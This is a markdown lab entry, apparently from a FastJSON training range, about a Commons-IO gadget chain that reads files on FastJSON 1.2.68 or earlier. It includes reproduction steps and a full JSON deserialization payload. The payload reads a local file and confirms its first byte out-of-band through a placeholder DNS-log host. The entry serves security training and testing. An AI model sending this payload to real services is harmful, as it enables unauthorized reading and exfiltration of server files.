---
id: v168-readfile-dns
title: Commons-IO File Read — DNSLOG Exfiltration (First-byte Verification Only)
category: FastJSON <=1.2.68 File Read/Write
navLabel: Read file (DNSLOG)
navOrder: 17
learnOrder: 31
difficulty: Beginner
affected: Original scenario
scenario: v168-readfile-dns
businessEndpoint: /api/parse
businessField: prefs
summary: Testing on this range shows that this chain can only reliably verify first-byte/single-byte OOB; multi-byte prefixes fail during ByteOrderMark construction, so full file reading is not supported. The tab remains to view the payload and limitations; the automatic DNSLOG probing tool is hidden for now.
source: 1.0.0
versions: <=1.2.68
---

# Commons-IO File Read — DNSLOG Exfiltration (First-byte Verification Only)

## Overview
Testing on this range shows that this chain can only reliably verify first-byte/single-byte OOB; multi-byte prefixes fail during ByteOrderMark construction, so full file reading is not supported. The tab remains to view the payload and limitations; the automatic DNSLOG probing tool is hidden for now.

## Scenario information
- Limitation: first-byte/single-byte verification only
- Not supported: full file read
- Dependency: commons-io

## Reproduction steps
1. Read the principle and scenario information above;
2. Send the payload below in the business scenario on the right or in expert mode (/api/parse);
3. Observe the verification panel (business response / artifacts / beacon / command output).

## Payload (original scenario)
```json
{
  "abc":{"@type":"java.lang.AutoCloseable","@type":"org.apache.commons.io.input.BOMInputStream","delegate":{"@type":"org.apache.commons.io.input.ReaderInputStream","reader":{"@type":"jdk.nashorn.api.scripting.URLReader","url":"file:///<LEGACY_PROJECT_ROOT>/poc-temp/read/v168-read-proof.txt"},"charsetName":"UTF-8","bufferSize":1024},"boms":[{"@type":"org.apache.commons.io.ByteOrderMark","charsetName":"UTF-8","bytes":[114,111,111,116]}]},
  "address":{"@type":"java.lang.AutoCloseable","@type":"org.apache.commons.io.input.BOMInputStream","delegate":{"@type":"org.apache.commons.io.input.ReaderInputStream","reader":{"@type":"jdk.nashorn.api.scripting.URLReader","url":"http://YOUR.dnslog.cn"},"charsetName":"UTF-8","bufferSize":1024},"boms":[{"$ref":"$.abc.BOM[0]"}]},
  "xxx":{"$ref":"$.address.BOM[0]"}
}
```

## Notes
This article was imported in full from the 1.0.0 original project scenario "Commons-IO File Read — DNSLOG Exfiltration (First-byte Verification Only)" to keep the knowledge entry complete; detailed chain-level tracking can be expanded in later versions.

## Sources
- FastJSON Range 1.0.0 scenario: `v168-readfile-dns`
- Default endpoint: `/api/parse`
